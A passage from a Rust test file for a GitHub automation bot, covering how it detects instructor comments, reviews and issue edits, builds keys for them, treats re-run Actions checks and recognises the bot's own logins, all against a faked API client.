                let node = json!({"body": finding("nit", &[]), "author": author});
                for broken in [
                    Value::Null,
                    json!({}),
                    json!([]),
                    json!("one"),
                    json!({"totalCount": 1}),
                    json!({"totalCount": 1, "nodes": []}),
                    json!({"totalCount": 1, "nodes": null}),
                    json!({"totalCount": 1, "nodes": [null]}),
                    json!({"totalCount": 1, "nodes": [{"author": author}]}),
                    json!({"totalCount": 1, "nodes": [{"body": null, "author": author}]}),
                    json!({"nodes": [node]}),
                    json!({"totalCount": null, "nodes": [node]}),
                    json!({"totalCount": "1", "nodes": [node]}),
                ] {
                    assert_blocks(open(broken.clone()));
                    let resolved = json!({"isResolved": true, "comments": broken});
                    assert_eq!(read(vec![resolved]).threads, [true]);
                }
                assert_blocks(json!({"isResolved": false}));
            }

            #[test]
            fn one_blocking_thread_among_passing_ones_still_counts() {
                let got = read(vec![
                    bot(&finding("nit", &[])),
                    bot(&finding("action", &[])),
                    open(comments(1, "User", "Why?")),
                    json!({"isResolved": true, "comments": comments(4, "User", "Done")}),
                ]);
                assert_eq!(got.threads, [true, false, false, true]);
                assert_eq!(got.unresolved_threads(), 2);
            }
        }
    }

    mod an_instructor_wrote {
        use super::*;

        const READY_AT: &str = "2026-10-04T10:00:00Z";
        const BEFORE: &str = "2026-10-04T09:00:00Z";
        const AFTER: &str = "2026-10-04T11:00:00Z";
        const LISTS: [&str; 4] = [
            "repos/rawphp/softfac/pulls/7/reviews?per_page=100",
            "repos/rawphp/softfac/pulls/7/comments?per_page=100",
            "repos/rawphp/softfac/issues/7/comments?per_page=100",
            "repos/rawphp/softfac/issues/6/comments?per_page=100",
        ];
        const REVIEWS: usize = 0;
        const INLINE: usize = 1;
        const ON_THE_PR: usize = 2;
        const ON_THE_ISSUE: usize = 3;

        fn list_call(path: &str) -> Vec<String> {
            args(&["api", path, "--paginate"])
        }

        fn labelled(events: &[Value]) -> String {
            approval_reply(events, events.len(), None, &[])
        }

        fn never_edited() -> String {
            labelled(&[ready_on(READY_AT, "tom")])
        }

        fn row(login: &str) -> Value {
            row_at(login, AFTER)
        }

        fn row_at(login: &str, at: &str) -> Value {
            json!({"user": {"login": login}, "created_at": at, "updated_at": at, "body": "rename it"})
        }

        fn review(login: &str, state: &str, body: Value) -> Value {
            json!({"user": {"login": login}, "state": state, "body": body})
        }

        fn scripted(lists: [String; 4], history: String) -> FakeTracker {
            let fake = FakeTracker::new();
            for (path, rows) in LISTS.iter().zip(lists) {
                fake.on(list_call(path), Answer::ok(rows));
            }
            fake.on(approval_call(), Answer::ok(history));
            fake
        }

        fn read(fake: &FakeTracker) -> Result<InstructorWords, TrackerError> {
            instructor_wrote(fake, REPO, 6, 7, &names(&["tom", "rawphp"]))
        }

        fn wrote(fake: &FakeTracker) -> bool {
            match read(fake).unwrap() {
                InstructorWords::Nothing => false,
                InstructorWords::Written => true,
                InstructorWords::ReadyNotShown => panic!("the first factory:ready is not shown"),
            }
        }

        fn nothing_in_any_list() -> [String; 4] {
            [(); 4].map(|()| "[]".to_string())
        }

        fn wrote_in(list: usize, rows: &[Value]) -> bool {
            let mut lists = nothing_in_any_list();
            lists[list] = rest_reply(rows);
            wrote(&scripted(lists, never_edited()))
        }

        fn on_the_issue(rows: &[Value], events: &[Value], total: usize) -> InstructorWords {
            let mut lists = nothing_in_any_list();
            lists[ON_THE_ISSUE] = rest_reply(rows);
            let history = approval_reply(events, total, None, &[]);
            read(&scripted(lists, history)).unwrap()
        }

        fn wrote_in_the_body(last: Option<Edit>, newest_first: &[Edit], total: usize) -> bool {
            let ready = [ready_on(READY_AT, "tom")];
            let history = approval_reply_raw(&ready, 1, last, newest_first, total);
            wrote(&scripted(nothing_in_any_list(), history))
        }

        fn edited_by(oldest_first: &[Edit]) -> bool {
            let last = oldest_first.last().copied();
            wrote_in_the_body(last, &newest_first(oldest_first), oldest_first.len())
        }

        #[test]
        fn a_pull_request_and_an_issue_nobody_wrote_on_are_clean_after_every_list_is_read() {
            let fake = scripted(nothing_in_any_list(), never_edited());
            assert_eq!(read(&fake).unwrap(), InstructorWords::Nothing);
            let mut calls: Vec<Vec<String>> = LISTS.iter().map(|path| list_call(path)).collect();
            calls.push(approval_call());
            assert_eq!(fake.calls(), calls);
        }

        #[test]
        fn an_instructors_comment_holds_wherever_it_is_and_on_the_pull_request_at_any_time() {
            for list in [INLINE, ON_THE_PR, ON_THE_ISSUE] {
                assert!(wrote_in(list, &[row("tom")]), "{list}");
                assert!(wrote_in(list, &[row("RawPHP")]), "{list}");
            }
            for list in [INLINE, ON_THE_PR] {
                assert!(wrote_in(list, &[row_at("tom", BEFORE)]), "{list}");
            }
        }

        #[test]
        fn a_comment_on_the_issue_holds_from_the_second_it_was_first_set_to_ready() {
            assert!(!wrote_in(ON_THE_ISSUE, &[row_at("tom", BEFORE)]));
            assert!(wrote_in(ON_THE_ISSUE, &[row_at("tom", READY_AT)]));
            let undated = json!({"user": {"login": "tom"}, "body": "rename it"});
            assert!(wrote_in(ON_THE_ISSUE, &[undated]));
        }

        #[test]
        fn setting_the_issue_to_ready_again_hides_nothing_written_since_the_first_time() {
            let mut events = vec![
                ready_on(READY_AT, "tom"),
                ready_off("2026-10-04T10:30:00Z", bot("foundry")),
                ready_on("2026-10-04T12:00:00Z", "tom"),
            ];
            let between = [row_at("tom", AFTER)];
            for _ in 0..2 {
                let said = on_the_issue(&between, &events, events.len());
                assert_eq!(said, InstructorWords::Written);
                let early = on_the_issue(&[row_at("tom", BEFORE)], &events, events.len());
                assert_eq!(early, InstructorWords::Nothing);
                events.reverse();
            }
        }

        #[test]
        fn an_issue_whose_first_ready_github_does_not_show_is_never_a_clean_answer() {
            let other = label_event("LabeledEvent", READY_AT, "tom", "bug");
            for events in [
                vec![],
                vec![other.clone()],
                vec![ready_off(READY_AT, "tom")],
                vec![rename_event(BEFORE, "stranger")],
            ] {
                let said = on_the_issue(&[], &events, events.len());
                assert_eq!(said, InstructorWords::ReadyNotShown, "{events:?}");
            }
            let ready = ready_on(READY_AT, "tom");
            let hidden = on_the_issue(&[], std::slice::from_ref(&ready), 2);
            assert_eq!(hidden, InstructorWords::ReadyNotShown);
            let mut events = vec![ready];
            events.resize(HISTORY_PAGE - 1, other.clone());
            let whole = on_the_issue(&[], &events, HISTORY_PAGE - 1);
            assert_eq!(whole, InstructorWords::Nothing);
            events.push(other);
            let full = on_the_issue(&[], &events, HISTORY_PAGE);
            assert_eq!(full, InstructorWords::ReadyNotShown);
        }

        #[test]
        fn a_comment_edited_after_it_was_written_holds_by_its_author_whoever_edited_it() {
            let mut edited = row("tom");
            edited["updated_at"] = json!(AFTER);
            edited["body"] = json!("do not merge");
            for list in [INLINE, ON_THE_PR, ON_THE_ISSUE] {
                assert!(wrote_in(list, &[edited.clone()]), "{list}");
            }
        }

        #[test]
        fn an_instructors_comment_that_carries_a_factory_marker_holds() {
            let mut marked = row("tom");
            marked["body"] = json!(format!("fine\n\n{MARKER}"));
            for list in [INLINE, ON_THE_PR, ON_THE_ISSUE] {
                assert!(wrote_in(list, &[marked.clone()]), "{list}");
            }
            let marked = review("tom", "COMMENTED", json!(format!("fine\n\n{MARKER}")));
            assert!(wrote_in(REVIEWS, &[marked]));
        }

        #[test]
        fn what_the_app_an_outsider_or_a_deleted_account_wrote_holds_nothing() {
            let deleted = json!({"user": null, "body": "gone", "state": "COMMENTED"});
            for list in [REVIEWS, INLINE, ON_THE_PR, ON_THE_ISSUE] {
                let mut by_others = vec![row("foundry[bot]"), row("tom[bot]"), row("stranger")];
                by_others.push(deleted.clone());
                assert!(!wrote_in(list, &by_others), "{list}");
            }
            let requested = review("foundry[bot]", "CHANGES_REQUESTED", json!("no"));
            assert!(!wrote_in(REVIEWS, &[requested]));
        }

        #[test]
        fn an_instructors_review_holds_in_every_state_but_an_approval_that_says_nothing() {
            for bare in [json!(""), json!("  \n"), Value::Null] {
                assert!(!wrote_in(REVIEWS, &[review("tom", "APPROVED", bare)]));
            }
            assert!(wrote_in(
                REVIEWS,
                &[review("tom", "APPROVED", json!("LGTM"))]
            ));
            for state in ["CHANGES_REQUESTED", "COMMENTED", "DISMISSED", "PENDING"] {
                for body in [json!(""), json!("rename it")] {
                    assert!(wrote_in(REVIEWS, &[review("tom", state, body)]), "{state}");
                }
            }
            let stateless = json!({"user": {"login": "tom"}, "body": ""});
            assert!(wrote_in(REVIEWS, &[stateless]));
        }

        #[test]
        fn an_approval_that_says_nothing_holds_with_an_inline_comment_of_an_instructors() {
            let bare = rest_reply(&[review("tom", "APPROVED", json!(""))]);
            let inline = |login: &str| rest_reply(&[row(login)]);
            let empty = || "[]".to_string();
            let with = |inline: String| {
                let lists = [bare.clone(), inline, empty(), empty()];
                wrote(&scripted(lists, never_edited()))
            };
            assert!(with(inline("tom")));
            assert!(!with(inline("stranger")));
        }

        #[test]
        fn a_comment_on_a_later_page_holds() {
            for list in [REVIEWS, INLINE, ON_THE_PR, ON_THE_ISSUE] {
                let first = rest_reply(&[row("stranger")]);
                let second = rest_reply(&[review("tom", "COMMENTED", json!("rename it"))]);
                let mut lists = nothing_in_any_list();
                lists[list] = format!("{first}{second}");
                assert!(wrote(&scripted(lists, never_edited())), "{list}");
            }
        }

        #[test]
        fn an_issue_comment_written_before_the_issue_was_ready_and_edited_after_it_holds() {
            let mut edited = row("tom");
            edited["created_at"] = json!("2020-01-01T00:00:00Z");
            edited["updated_at"] = json!(AFTER);
            assert!(wrote_in(ON_THE_ISSUE, &[edited]));
        }

        #[test]
        fn a_body_an_instructor_edited_since_the_issue_was_ready_holds_whoever_wrote_it_or_edited_it_last()
         {
            let created = e(CREATED, "stranger");
            let ours = e(AFTER, "tom");
            let app = e("2026-10-04T11:30:00Z", bot("foundry"));
            assert!(edited_by(&[created, ours]));
            assert!(edited_by(&[created, ours, app]));
            assert!(edited_by(&[created, e(READY_AT, "tom")]));
        }

        #[test]
        fn a_body_edited_before_the_issue_was_ready_or_by_others_since_holds_nothing() {
            let created = e(CREATED, "tom");
            assert!(!edited_by(&[created]));
            assert!(!edited_by(&[created, e(BEFORE, "tom")]));
            assert!(!edited_by(&[created, e(AFTER, "stranger")]));
            assert!(!edited_by(&[created, e(AFTER, bot("tom"))]));
        }

        #[test]
        fn a_body_whose_edits_since_the_issue_was_ready_cannot_all_be_read_holds() {
            let stranger = e(AFTER, "stranger");
            let early = e(BEFORE, "stranger");
            assert!(wrote_in_the_body(Some(stranger), &[stranger], 2));
            assert!(!wrote_in_the_body(Some(stranger), &[stranger, early], 3));
            assert!(wrote_in_the_body(Some(stranger), &[], 0));
            let stale = e("2026-10-04T11:30:00Z", "stranger");
            assert!(wrote_in_the_body(Some(stale), &[stranger, early], 2));
            assert!(edited_by(&[e(CREATED, "tom"), e(AFTER, NOBODY)]));
        }

        #[test]
        fn a_title_an_instructor_renamed_since_the_issue_was_ready_holds() {
            let renamed = |at: &str, who: Who<'static>| {
                let mut events = [ready_on(READY_AT, "tom"), rename_event(at, who)];
                events.sort_by_key(|event| event["createdAt"].to_string());
                wrote(&scripted(nothing_in_any_list(), labelled(&events)))
            };
            assert!(renamed(AFTER, "tom".into()));
            assert!(renamed(READY_AT, "RawPHP".into()));
            assert!(renamed(AFTER, NOBODY));
            assert!(!renamed(BEFORE, "tom".into()));
            assert!(!renamed(AFTER, "stranger".into()));
            assert!(!renamed(AFTER, bot("tom")));
        }

        #[test]
        fn a_list_or_a_history_that_cannot_be_read_is_an_error_and_never_a_clean_answer() {
            for missing in 0..=LISTS.len() {
                let fake = FakeTracker::new();
                for (at, path) in LISTS.iter().enumerate() {
                    if at != missing {
                        fake.on(list_call(path), Answer::ok("[]"));
                    }
                }
                if missing != LISTS.len() {
                    fake.on(approval_call(), Answer::ok(never_edited()));
                }
                read(&fake).unwrap_err();
            }
            let mut lists = nothing_in_any_list();
            lists[ON_THE_ISSUE] = rest_reply(&[row_at("tom", "yesterday")]);
            read(&scripted(lists, never_edited())).unwrap_err();
        }
    }

    mod the_words_with_their_keys {
        use super::*;

        const READY_AT: &str = "2026-10-04T10:00:00Z";
        const BEFORE: &str = "2026-10-04T09:00:00Z";
        const AFTER: &str = "2026-10-04T11:00:00Z";
        const LATER: &str = "2026-10-04T12:00:00Z";
        const LISTS: [&str; 4] = [
            "repos/rawphp/softfac/pulls/7/reviews?per_page=100",
            "repos/rawphp/softfac/pulls/7/comments?per_page=100",
            "repos/rawphp/softfac/issues/7/comments?per_page=100",
            "repos/rawphp/softfac/issues/6/comments?per_page=100",
        ];
        const REVIEWS: usize = 0;
        const IN_THE_DIFF: usize = 1;
        const ON_THE_PR: usize = 2;
        const ON_THE_ISSUE: usize = 3;
        const ASKED: &str = "**A person must decide.**\n\n<!-- foundry-decision 2254-1 -->";

        fn list_call(path: &str) -> Vec<String> {
            args(&["api", path, "--paginate"])
        }

        fn row(id: u64, login: &str, at: &str) -> Value {
            json!({"id": id, "user": {"login": login}, "updated_at": at, "body": "rename it"})
        }

        fn asked(id: u64, login: &str, at: &str) -> Value {
            let mut asked = row(id, login, at);
            asked["body"] = json!(ASKED);
            asked
        }

        fn review(id: u64, login: &str, state: &str, body: &str) -> Value {
            json!({
                "id": id, "node_id": format!("PRR_{id}"), "user": {"login": login},
                "state": state, "body": body, "submitted_at": AFTER,
            })
        }

        fn ready() -> String {
            history(&[ready_on(READY_AT, "tom")], &[])
        }

        fn history(events: &[Value], oldest_first: &[Edit]) -> String {
            let last = oldest_first.last().copied();
            approval_reply(events, events.len(), last, oldest_first)
        }

        fn scripted(filled: &[(usize, Vec<Value>)], history: String) -> FakeTracker {
            let fake = FakeTracker::new();
            for (at, path) in LISTS.iter().enumerate() {
                let rows = filled.iter().find(|(list, _)| *list == at);
                let rows = rows.map_or("[]".into(), |(_, rows)| rest_reply(rows));
                fake.on(list_call(path), Answer::ok(rows));
            }
            fake.on(approval_call(), Answer::ok(history));
            fake
        }

        fn read(fake: &FakeTracker) -> Result<WordsRead, TrackerError> {
            instructor_words(fake, REPO, 6, 7, &names(&["tom", "rawphp"]))
        }

        fn said(fake: &FakeTracker) -> (Vec<String>, Vec<String>) {
            let read = read(fake).unwrap();
            assert!(read.ready_shown);
            let words = read.words.into_iter();
            words.map(|word| (word.key, word.text)).unzip()
        }

        fn keys(fake: &FakeTracker) -> Vec<String> {
            said(fake).0
        }

        fn reviewed(row: Value, last: Option<Edit>) -> FakeTracker {
            let id = row["node_id"].as_str().unwrap().to_string();
            let fake = scripted(&[(REVIEWS, vec![row])], ready());
            let nodes: Vec<Edit> = last.into_iter().collect();
            let answer = editor_reply_raw(last, &nodes, nodes.len(), &id);
            fake.on(editor_call(&ids(&[&id])), Answer::ok(answer));
            fake
        }

        #[test]
        fn nobodys_words_are_no_words_and_every_list_is_read() {
            let fake = scripted(&[], ready());
            let said = read(&fake).unwrap();
            assert_eq!(said.words, vec![]);
            assert!(said.ready_shown);
            let mut calls: Vec<Vec<String>> = LISTS.iter().map(|path| list_call(path)).collect();
            calls.push(approval_call());
            assert_eq!(fake.calls(), calls);
        }

        #[test]
        fn an_edit_between_two_readies_is_a_word_on_the_issues_next_pull_request() {
            let mut events = vec![
                ready_on(READY_AT, "tom"),
                ready_off("2026-10-04T10:30:00Z", bot("foundry")),
                ready_on(LATER, "tom"),
            ];
            for _ in 0..2 {
                let edits = [e(BEFORE, "tom"), e(AFTER, "tom")];
                let fake = scripted(&[], history(&events, &edits));
                assert_eq!(keys(&fake), [format!("body:6@{AFTER}")]);
                events.reverse();
            }
        }

        #[test]
        fn every_comment_that_stands_has_a_key_of_githubs_id_and_time_of_change() {
            let fake = scripted(
                &[
                    (IN_THE_DIFF, vec![row(11, "tom", BEFORE)]),
                    (
                        ON_THE_PR,
                        vec![row(12, "RawPHP", BEFORE), row(13, "stranger", AFTER)],
                    ),
                    (
                        ON_THE_ISSUE,
                        vec![
                            row(14, "tom", BEFORE),
                            row(15, "tom", READY_AT),
                            row(16, "tom", AFTER),
                        ],
                    ),
                ],
                ready(),
            );
            let (keys, texts) = said(&fake);
            assert_eq!(
                keys,
                [
                    format!("inline:11@{BEFORE}"),
                    format!("comment:12@{BEFORE}"),
                    format!("comment:15@{READY_AT}"),
                    format!("comment:16@{AFTER}"),
                ]
            );
            assert_eq!(
                texts,
                [
                    "tom commented on the pull request.",
                    "RawPHP commented on the pull request.",
                    "tom commented on issue #6.",
                    "tom commented on issue #6.",
                ]
            );
        }

        #[test]
        fn an_edited_comment_is_a_new_word() {
            for list in [IN_THE_DIFF, ON_THE_PR, ON_THE_ISSUE] {
                let at = |at| keys(&scripted(&[(list, vec![row(11, "tom", at)])], ready()));
                assert_ne!(at(AFTER), at(LATER), "{list}");
                assert_eq!(at(AFTER), at(AFTER), "{list}");
            }
            let submitted = || review(21, "tom", "COMMENTED", "rename it");
            let untouched = reviewed(submitted(), None);
            let (written, texts) = said(&untouched);
            assert_eq!(written, [format!("review:21@{AFTER}")]);
            assert_eq!(texts, ["tom reviewed the pull request."]);
            let edited = reviewed(submitted(), Some(e(LATER, "tom")));
            assert_eq!(keys(&edited), [format!("review:21@{LATER}")]);
        }

        #[test]
        fn a_review_counts_in_every_state_but_an_approval_that_says_nothing() {
            for state in ["CHANGES_REQUESTED", "COMMENTED", "DISMISSED"] {
                let fake = reviewed(review(21, "tom", state, ""), None);
                assert_eq!(keys(&fake).len(), 1, "{state}");
            }
            let mut pending = review(21, "tom", "PENDING", "wait");
            pending["submitted_at"] = Value::Null;
            assert_eq!(keys(&reviewed(pending, None)), ["review:21@pending"]);
            let bare = review(21, "tom", "APPROVED", " \n");
            let fake = scripted(&[(REVIEWS, vec![bare])], ready());
            assert_eq!(keys(&fake), Vec::<String>::new());
            let said = reviewed(review(21, "tom", "APPROVED", "LGTM"), None);
            assert_eq!(keys(&said).len(), 1);
        }

        #[test]
        fn a_comment_that_asks_a_person_to_decide_counts_whichever_login_posted_it() {
            for login in ["foundry-director", "stranger", "foundry[bot]"] {
                let fake = scripted(
                    &[
                        (ON_THE_PR, vec![asked(12, login, BEFORE)]),
                        (
                            ON_THE_ISSUE,
                            vec![asked(14, login, BEFORE), asked(15, login, AFTER)],
                        ),
                    ],
                    ready(),
                );
                let (keys, texts) = said(&fake);
                assert_eq!(
                    keys,
                    [
                        format!("comment:12@{BEFORE}"),
                        format!("comment:15@{AFTER}")
                    ],
                    "{login}"
                );
                assert_eq!(
                    texts,
                    [
                        format!("{login} posted a decision for a person on the pull request."),
                        format!("{login} posted a decision for a person on issue #6."),
                    ]
                );
            }
            let mut deleted = asked(12, "x", AFTER);
            deleted["user"] = Value::Null;
            let fake = scripted(&[(ON_THE_PR, vec![deleted])], ready());
            assert_eq!(keys(&fake), [format!("comment:12@{AFTER}")]);
        }

        #[test]
        fn a_comment_that_only_talks_about_the_marker_is_nobodys_decision() {
            let mut quoted = row(12, "stranger", AFTER);
            quoted["body"] = json!("see `<!-- foundry-decision 2254-1 -->` in the code");
            let fake = scripted(&[(ON_THE_PR, vec![quoted])], ready());
            assert_eq!(keys(&fake), Vec::<String>::new());
        }

        #[test]
        fn every_edit_and_rename_of_the_issue_by_an_instructor_has_its_own_key() {
            let events = [
                ready_on(READY_AT, "tom"),
                rename_event(AFTER, "tom"),
                rename_event(LATER, "stranger"),
            ];
            let edits = [
                e(CREATED, "tom"),
                e(BEFORE, "tom"),
                e(AFTER, "tom"),
                e(AFTER, "rawphp"),
                e(LATER, "stranger"),
                e("2026-10-04T12:30:00Z", NOBODY),
            ];
            let fake = scripted(&[], history(&events, &edits));
            let (keys, texts) = said(&fake);
            assert_eq!(
                keys,
                [
                    format!("body:6@{AFTER}"),
                    format!("body:6@{AFTER}#2"),
                    "body:6@2026-10-04T12:30:00Z".to_string(),
                    format!("title:6@{AFTER}"),
                ]
            );
            assert_eq!(
                texts,
                [
                    "tom edited issue #6.",
                    "rawphp edited issue #6.",
                    "Somebody GitHub does not name edited issue #6.",
                    "tom renamed issue #6.",
                ]
            );
        }

        #[test]
        fn edits_github_does_not_show_are_a_word_that_changes_with_the_next_edit() {
            let cut = |last: Edit, total: usize| {
                let events = [ready_on(READY_AT, "tom")];
                let reply = approval_reply_raw(&events, 1, Some(last), &[last], total);
                scripted(&[], reply)
            };
            let (one, texts) = said(&cut(e(AFTER, "stranger"), 2));
            assert_eq!(one, [format!("edits:6@{AFTER}#2")]);
            assert_eq!(texts, ["GitHub does not show every edit of issue #6."]);
            assert_ne!(one, keys(&cut(e(AFTER, "stranger"), 3)));
            assert_ne!(one, keys(&cut(e(LATER, "stranger"), 2)));
        }

        #[test]
        fn an_issue_whose_first_ready_is_not_shown_still_gives_each_word_its_key() {
            let lists = [
                (ON_THE_PR, vec![row(12, "tom", AFTER)]),
                (ON_THE_ISSUE, vec![row(14, "tom", BEFORE)]),
            ];
            let edits = [e(CREATED, "stranger"), e(BEFORE, "tom")];
            let said = read(&scripted(&lists, history(&[], &edits))).unwrap();
            assert!(!said.ready_shown);
            let keys: Vec<String> = said.words.into_iter().map(|word| word.key).collect();
            assert_eq!(
                keys,
                [
                    format!("comment:12@{AFTER}"),
                    format!("comment:14@{BEFORE}"),
                    format!("body:6@{BEFORE}"),
                ]
            );
        }

        #[test]
        fn a_word_without_an_id_or_a_time_is_an_error_and_never_left_out() {
            for missing in ["id", "updated_at"] {
                for list in [IN_THE_DIFF, ON_THE_PR, ON_THE_ISSUE] {
                    let mut partial = row(11, "tom", AFTER);
                    partial[missing] = Value::Null;
                    read(&scripted(&[(list, vec![partial])], ready())).unwrap_err();
                }
            }
            for missing in ["id", "submitted_at"] {
                let mut partial = review(21, "tom", "COMMENTED", "no");
                partial[missing] = Value::Null;
                read(&reviewed(partial, None)).unwrap_err();
            }
            let mut nameless = review(21, "tom", "COMMENTED", "no");
            nameless["node_id"] = Value::Null;
            read(&scripted(&[(REVIEWS, vec![nameless])], ready())).unwrap_err();
            let gone = scripted(
                &[(REVIEWS, vec![review(21, "tom", "COMMENTED", "no")])],
                ready(),
            );
            let nobody = json!({"data": {"nodes": [null]}}).to_string();
            gone.on(editor_call(&ids(&["PRR_21"])), Answer::ok(nobody));
            read(&gone).unwrap_err();
        }

        #[test]
        fn a_list_or_a_history_that_cannot_be_read_is_an_error() {
            for missing in 0..=LISTS.len() {
                let fake = FakeTracker::new();
                for (at, path) in LISTS.iter().enumerate() {
                    if at != missing {
                        fake.on(list_call(path), Answer::ok("[]"));
                    }
                }
                if missing != LISTS.len() {
                    fake.on(approval_call(), Answer::ok(ready()));
                }
                read(&fake).unwrap_err();
            }
        }
    }

    mod actions_rerun {
        use super::*;

        const FIRST: &str = "https://github.com/rawphp/softfac/actions/runs/77/job/501";
        const SECOND: &str = "https://github.com/rawphp/softfac/actions/runs/77/job/502";

        fn gate_at(status: &str, conclusion: Option<&str>, url: &str) -> Value {
            json!({
                "name": "gate",
                "status": status,
                "conclusion": conclusion,
                "html_url": url,
                "app_id": ACTIONS_APP_ID,
            })
        }

        fn run_call() -> Vec<String> {
            args(&[
                "api",
                "repos/rawphp/softfac/actions/runs/77",
                "--jq",
                "{status, run_attempt}",
            ])
        }

        fn job_call() -> Vec<String> {
            args(&[
                "api",
                "repos/rawphp/softfac/actions/jobs/501",
                "--jq",
                "{status, run_attempt}",
            ])
        }

        fn attempt(status: &str, run_attempt: u64) -> Answer {
            Answer::ok(json!({"status": status, "run_attempt": run_attempt}).to_string())
        }

        fn red_with(run: Answer, job: Answer) -> FakeTracker {
            let fake = FakeTracker::new();
            fake.on(
                actions_call(),
                Answer::ok(page(&[gate_at("completed", Some("failure"), FIRST)])),
            );
            fake.on(run_call(), run);
            fake.on(job_call(), job);
            fake
        }

        fn gate_of(fake: &FakeTracker) -> CheckStatus {
            actions_checks(fake, REPO, BASE_SHA, &names(&["gate"]))
                .unwrap()
                .remove(0)
        }

        #[test]
        fn a_failed_check_whose_run_has_a_later_attempt_in_progress_reads_pending() {
            let fake = red_with(attempt("in_progress", 2), attempt("completed", 1));
            let got = gate_of(&fake);
            assert_eq!(got.state, CheckState::Pending);
            assert_eq!(got.conclusion, "in_progress");
            assert_eq!(got.url.as_deref(), Some(FIRST));
            assert_eq!(fake.calls(), vec![actions_call(), run_call(), job_call()]);
        }

        #[test]
        fn a_failed_check_whose_run_has_a_later_attempt_queued_reads_pending() {
            let fake = red_with(attempt("queued", 2), attempt("completed", 1));
            assert_eq!(gate_of(&fake).state, CheckState::Pending);
        }

        #[test]
        fn red_then_a_later_attempt_in_progress_then_green_reads_failed_pending_passed() {
            let fake = FakeTracker::new();
            fake.on(
                actions_call(),
                Answer::ok(page(&[gate_at("completed", Some("failure"), FIRST)])),
            );
            fake.on(
                actions_call(),
                Answer::ok(page(&[gate_at("completed", Some("failure"), FIRST)])),
            );
            fake.on(
                actions_call(),
                Answer::ok(page(&[gate_at("completed", Some("success"), SECOND)])),
            );
            fake.on(run_call(), attempt("completed", 1));
            fake.on(run_call(), attempt("in_progress", 2));
            fake.on(job_call(), attempt("completed", 1));
            fake.on(job_call(), attempt("completed", 1));
            assert_eq!(gate_of(&fake).state, CheckState::Failed);
            assert_eq!(gate_of(&fake).state, CheckState::Pending);
            assert_eq!(gate_of(&fake).state, CheckState::Passed);
        }

        #[test]
        fn a_failed_check_whose_run_is_still_on_its_attempt_stays_failed() {
            let fake = red_with(attempt("in_progress", 1), attempt("completed", 1));
            let got = gate_of(&fake);
            assert_eq!(got.state, CheckState::Failed);
            assert_eq!(got.conclusion, "failure");
        }

        #[test]
        fn a_failed_check_whose_run_completed_stays_failed() {
            let fake = red_with(attempt("completed", 2), attempt("completed", 1));
            assert_eq!(gate_of(&fake).state, CheckState::Failed);
        }

        #[test]
        fn a_failed_check_whose_run_or_job_cannot_be_read_stays_failed() {
            let fake = red_with(
                Answer::fail(1, "HTTP 403: Resource not accessible"),
                attempt("completed", 1),
            );
            assert_eq!(gate_of(&fake).state, CheckState::Failed);
            let fake = red_with(
                attempt("in_progress", 2),
                Answer::fail(1, "HTTP 404: Not Found"),
            );
            assert_eq!(gate_of(&fake).state, CheckState::Failed);
        }

        #[test]
        fn a_failed_check_whose_page_is_not_a_job_of_this_repo_asks_nothing_more() {
            for url in [
                "https://github.com/someone/else/actions/runs/77/job/501",
                "https://github.com/rawphp/softfac/actions/runs/77/job/gate",
                "https://github.com/rawphp/softfac/runs/501",
            ] {
                let fake = FakeTracker::answering([Answer::ok(page(&[gate_at(
                    "completed",
                    Some("failure"),
                    url,
                )]))]);
                assert_eq!(gate_of(&fake).state, CheckState::Failed, "{url}");
                assert_eq!(fake.calls().len(), 1, "{url}");
            }
        }

        #[test]
        fn a_failed_check_and_a_later_attempt_read_by_every_app_reads_pending() {
            let fake = FakeTracker::new();
            fake.on(
                checks_call(),
                Answer::ok(page(&[json!({
                    "name": "gate",
                    "status": "completed",
                    "conclusion": "failure",
                    "html_url": FIRST,
                })])),
            );
            fake.on(run_call(), attempt("in_progress", 2));
            fake.on(job_call(), attempt("completed", 1));
            let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"]))
                .unwrap()
                .remove(0);
            assert_eq!(got.state, CheckState::Pending);
        }
    }

    mod factory_identity {
        use super::*;

        const BOT: &str = "acme-foundry[bot]";

        fn identity() -> FactoryIdentity {
            FactoryIdentity {
                logins: vec!["second".into(), "first".into()],
                bots: vec![BOT.into()],
            }
        }

        #[test]
        fn the_acting_login_is_the_factory_in_any_case() {
            let identity = identity();
            for login in ["second", "Second", "SECOND"] {
                assert!(identity.is_factory(login, None), "{login}");
                assert!(identity.is_factory(login, Some("User")), "{login}");
                assert!(identity.is_own_comment(Some(login)), "{login}");
                assert!(identity.is_own_login(login), "{login}");
            }
        }

        #[test]
        fn an_earlier_login_the_factory_fell_back_from_is_still_the_factory() {
            let identity = identity();
            for login in ["first", "FIRST"] {
                assert!(identity.is_factory(login, None), "{login}");
                assert!(identity.is_own_comment(Some(login)), "{login}");
                assert!(identity.is_own_login(login), "{login}");
            }
        }

        #[test]
        fn the_projects_app_bot_is_the_factory_in_each_spelling_but_is_no_assignee() {
            let identity = identity();
            assert!(identity.is_factory(BOT, None));
            assert!(identity.is_factory("ACME-Foundry[bot]", None));
            assert!(identity.is_factory("app/acme-foundry", None));
            assert!(identity.is_factory("acme-foundry", Some("Bot")));
            assert!(!identity.is_factory("acme-foundry", Some("User")));
            assert!(!identity.is_factory("acme-foundry", None));
            assert!(identity.is_own_comment(Some(BOT)));
            assert!(!identity.is_own_login(BOT));
            let no_app = FactoryIdentity {
                bots: Vec::new(),
                ..identity
            };
            assert!(!no_app.is_factory(BOT, None));
            assert!(!no_app.is_own_comment(Some(BOT)));
        }

        #[test]
        fn a_login_read_as_a_bot_is_not_the_factory_by_its_name() {
            let identity = identity();
            assert!(!identity.is_factory("first", Some("Bot")));
            assert!(!identity.is_factory("second", Some("Bot")));
        }

        #[test]
        fn a_deleted_author_is_never_the_factory() {
            assert!(!identity().is_own_comment(None));
        }

        #[test]
        fn any_other_login_or_app_is_not_the_factory() {
            let identity = identity();
            for login in ["mallory", "firstly", "app/other-app", "other-app[bot]", ""] {
                assert!(!identity.is_factory(login, None), "{login}");
                assert!(!identity.is_own_comment(Some(login)), "{login}");
                assert!(!identity.is_own_login(login), "{login}");
            }
        }

        #[test]
        fn a_claims_removal_of_ready_by_an_earlier_login_is_the_factorys() {
            let identity = FactoryIdentity {
                logins: vec!["second".into(), PROJECT.into()],
                bots: Vec::new(),
            };
            let mut events = vec![labeled(LABELED, "tom", READY)];
            events.extend(swap_by(AFTER, PROJECT));
            let issue = issue_of(events, &[], None, None);
            assert_eq!(
                judge_claimed_approval(&issue, READY, &identity, &names(&["tom"])),
                approved(LABELED, "tom")
            );
            let stranger = FactoryIdentity {
                logins: vec!["second".into()],
                bots: Vec::new(),
            };
            assert_ne!(
